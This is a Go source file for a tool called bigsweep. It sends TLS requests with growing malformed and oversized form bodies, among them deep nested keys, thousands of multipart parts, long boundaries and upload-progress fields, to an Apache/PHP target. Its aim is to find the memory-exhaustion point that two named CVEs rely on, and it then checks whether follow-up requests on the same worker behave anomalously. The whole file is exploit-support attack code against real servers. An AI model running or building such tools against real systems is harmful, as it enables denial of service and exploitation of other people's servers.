// Command bigsweep probes the Apache/PHP instance for the memory-limit boundary
// that CVE-2026-109618 needs: a request body big enough that PHP runs out of
// memory while parsing it. Producer and consumer go over one TLS connection so
// the same Apache worker handles both, which is what CVE-2026-109619 requires.
package main

import (
	"bufio"
	"crypto/tls"
	"flag"
	"fmt"
	"io"
	"net"
	"strconv"
	"strings"
	"time"
)

var (
	host     = flag.String("host", "", "host:port")
	mode     = flag.String("mode", "urlenc", "urlenc | multipart | progress | fields")
	from     = flag.Int("from", 1<<20, "first body size in bytes")
	to       = flag.Int("to", 1<<30, "last body size in bytes")
	factor   = flag.Int("factor", 2, "size multiplier per step")
	pad      = flag.String("pad", "a", "single character body filler")
	probe    = flag.Bool("probe", false, "also send a plain GET after each pair")
	ncons    = flag.Int("consumers", 1, "consumer requests to send after the producer")
	progname = flag.Int("progname", len("PHP_SESSION_UPLOAD_PROGRESS"), "length of the upload-progress field name")
	progval  = flag.Int("progval", 64, "length of the upload-progress field value")
	partlen  = flag.Int("partlen", 8, "value length per part in many/manyfile modes, where -from/-to are part counts")
)

func body(kind string, n int) (string, string) {
	pad := strings.Repeat(*pad, 4096)
	switch kind {
	case "multipart":
		var b strings.Builder
		fmt.Fprintf(&b, "--B\r\nContent-Disposition: form-data; name=\"f0\"; filename=\"f0.txt\"\r\nContent-Type: text/plain\r\n\r\n")
		written := 0
		for written < n {
			take := len(pad)
			if written+take > n {
				take = n - written
			}
			b.WriteString(pad[:take])
			written += take
		}
		b.WriteString("\r\n--B--\r\n")
		return "multipart/form-data; boundary=B", b.String()
	case "deep":
		var b strings.Builder
		for i := 0; i < n; i++ {
			b.WriteString("a[b]")
		}
		b.WriteString("=x")
		return "application/x-www-form-urlencoded", b.String()
	case "vars":
		var b strings.Builder
		for i := 0; i < n; i++ {
			fmt.Fprintf(&b, "f%d=v%d&", i, i)
		}
		return "application/x-www-form-urlencoded", b.String()
	case "keylen":
		return "application/x-www-form-urlencoded", strings.Repeat("k", n) + "=1"
	case "namelen":
		body := "--B\r\nContent-Disposition: form-data; name=\"" + strings.Repeat("n", n) +
			"\"; filename=\"f.txt\"\r\nContent-Type: text/plain\r\n\r\nDATA\r\n--B--\r\n"
		return "multipart/form-data; boundary=B", body
	case "fnamelen":
		body := "--B\r\nContent-Disposition: form-data; name=\"f\"; filename=\"" + strings.Repeat("f", n) +
			".txt\"\r\nContent-Type: text/plain\r\n\r\nDATA\r\n--B--\r\n"
		return "multipart/form-data; boundary=B", body
	case "boundary":
		bnd := strings.Repeat("b", n)
		body := "--" + bnd + "\r\nContent-Disposition: form-data; name=\"f\"; filename=\"f.txt\"\r\nContent-Type: text/plain\r\n\r\nDATA\r\n--" + bnd + "--\r\n"
		return "multipart/form-data; boundary=" + bnd, body
	case "disposition":
		body := "--B\r\nContent-Disposition: form-data; name=\"f\"; filename=\"f.txt\"; " +
			strings.Repeat("x=", n) + "\r\nContent-Type: text/plain\r\n\r\nDATA\r\n--B--\r\n"
		return "multipart/form-data; boundary=B", body
	case "progress":
		var b strings.Builder
		fmt.Fprintf(&b, "--B\r\nContent-Disposition: form-data; name=\"%s\"\r\n\r\n", strings.Repeat("P", *progname))
		b.WriteString(strings.Repeat("p", *progval))
		b.WriteString("\r\n--B\r\nContent-Disposition: form-data; name=\"f0\"; filename=\"f0.dat\"\r\nContent-Type: application/octet-stream\r\n\r\n")
		written := 0
		for written < n {
			take := len(pad)
			if written+take > n {
				take = n - written
			}
			b.WriteString(pad[:take])
			written += take
		}
		b.WriteString("\r\n--B--\r\n")
		return "multipart/form-data; boundary=B", b.String()
	case "fields":
		var b strings.Builder
		for written := 0; written < n; {
			name := "f" + strconv.Itoa(written/40)
			b.WriteString(name + "=")
			b.WriteString(pad[:24])
			b.WriteString("&")
			written += len(name) + 25
		}
		return "application/x-www-form-urlencoded", b.String()
	case "many", "manyfile":
		// n is the part count. Each part costs PHP a field hash entry, a
		// malloc'd name and value, and with a filename a temp file plus its
		// FILE buffer, so memory runs out at a small total body size.
		var b strings.Builder
		val := strings.Repeat("a", *partlen)
		for i := 0; i < n; i++ {
			if kind == "manyfile" {
				fmt.Fprintf(&b, "--B\r\nContent-Disposition: form-data; name=\"f%d\"; filename=\"f%d.txt\"\r\nContent-Type: text/plain\r\n\r\n%s\r\n", i, i, val)
			} else {
				fmt.Fprintf(&b, "--B\r\nContent-Disposition: form-data; name=\"f%d\"\r\n\r\n%s\r\n", i, val)
			}
		}
		b.WriteString("--B--\r\n")
		return "multipart/form-data; boundary=B", b.String()
	default:
		var b strings.Builder
		b.WriteString("k=")
		written := 2
		for written < n {
			take := len(pad)
			if written+take > n {
				take = n - written
			}
			b.WriteString(pad[:take])
			written += take
		}
		return "application/x-www-form-urlencoded", b.String()
	}
}

func post(kind string, n int, cookie string) string {
	ctype, payload := body(kind, n)
	var b strings.Builder
	fmt.Fprintf(&b, "POST /index.php HTTP/1.1\r\nHost: %s\r\nUser-Agent: bigsweep/1.0\r\nAccept: */*\r\n", *host)
	if cookie != "" {
		fmt.Fprintf(&b, "Cookie: %s\r\n", cookie)
	}
	fmt.Fprintf(&b, "Content-Type: %s\r\nContent-Length: %d\r\nConnection: keep-alive\r\n\r\n%s", ctype, len(payload), payload)
	return b.String()
}

func get(cookie string) string {
	var b strings.Builder
	fmt.Fprintf(&b, "GET /index.php HTTP/1.1\r\nHost: %s\r\nUser-Agent: bigsweep/1.0\r\nAccept: */*\r\n", *host)
	if cookie != "" {
		fmt.Fprintf(&b, "Cookie: %s\r\n", cookie)
	}
	b.WriteString("Connection: keep-alive\r\n\r\n")
	return b.String()
}

func exchange(c net.Conn, r *bufio.Reader, msg string) (string, int, error) {
	if _, err := io.WriteString(c, msg); err != nil {
		return "write-err", 0, err
	}
	_ = c.SetReadDeadline(time.Now().Add(25 * time.Second))
	status, err := readStatus(r)
	if err != nil {
		return status, 0, err
	}
	n, err := drain(r)
	return status, n, err
}

func readStatus(r *bufio.Reader) (string, error) {
	line, err := r.ReadString('\n')
	if err != nil {
		return "eof", err
	}
	parts := strings.Fields(line)
	if len(parts) < 2 {
		return strings.TrimSpace(line), nil
	}
	return parts[1], nil
}

// drain consumes the rest of one response and reports how many body bytes it held.
func drain(r *bufio.Reader) (int, error) {
	length := -1
	for {
		line, err := r.ReadString('\n')
		if err != nil {
			return 0, err
		}
		if line == "\r\n" || line == "\n" {
			break
		}
		if k, v, ok := strings.Cut(strings.TrimRight(line, "\r\n"), ":"); ok {
			if strings.EqualFold(strings.TrimSpace(k), "Content-Length") {
				length, _ = strconv.Atoi(strings.TrimSpace(v))
			}
		}
	}
	if length < 0 {
		return 0, nil
	}
	buf := make([]byte, length)
	n, err := io.ReadFull(r, buf)
	return n, err
}

func main() {
	flag.Parse()
	if *host == "" {
		fmt.Println("bigsweep: -host is required")
		return
	}
	for n := *from; n <= *to; n *= *factor {
		conn, err := tls.Dial("tcp", *host, &tls.Config{ServerName: strings.SplitN(*host, ":", 2)[0]})
		if err != nil {
			fmt.Printf("%-11d dial %v\n", n, err)
			continue
		}
		r := bufio.NewReader(conn)
		kind, _ := body(*mode, 1)
		cookie := ""
		if strings.Contains(kind, "multipart") {
			cookie = "PHPSESSID=sw" + strconv.Itoa(n)
		}
		st1, n1, err1 := exchange(conn, r, post(*mode, n, cookie))
		st2, n2, err2 := exchange(conn, r, get(cookie))
		note := ""
		if err1 != nil {
			note = " prod-err:" + err1.Error()
		}
		if err2 != nil {
			note += " cons-err:" + err2.Error()
		}
		for i := 1; i < *ncons; i++ {
			s, l, e := exchange(conn, r, get(cookie))
			if e != nil || s != "200" || l != 3431 {
				note += fmt.Sprintf(" ANOMALY#%d %s %d %v", i+1, s, l, e)
				break
			}
		}
		extra := ""
		if *probe {
			st3, n3, _ := exchange(conn, r, get(""))
			extra = fmt.Sprintf(" | probe %s %d", st3, n3)
		}
		fmt.Printf("%-11d prod %s %d | cons %s %d%s%s\n", n, st1, n1, st2, n2, extra, note)
		conn.Close()
	}
}
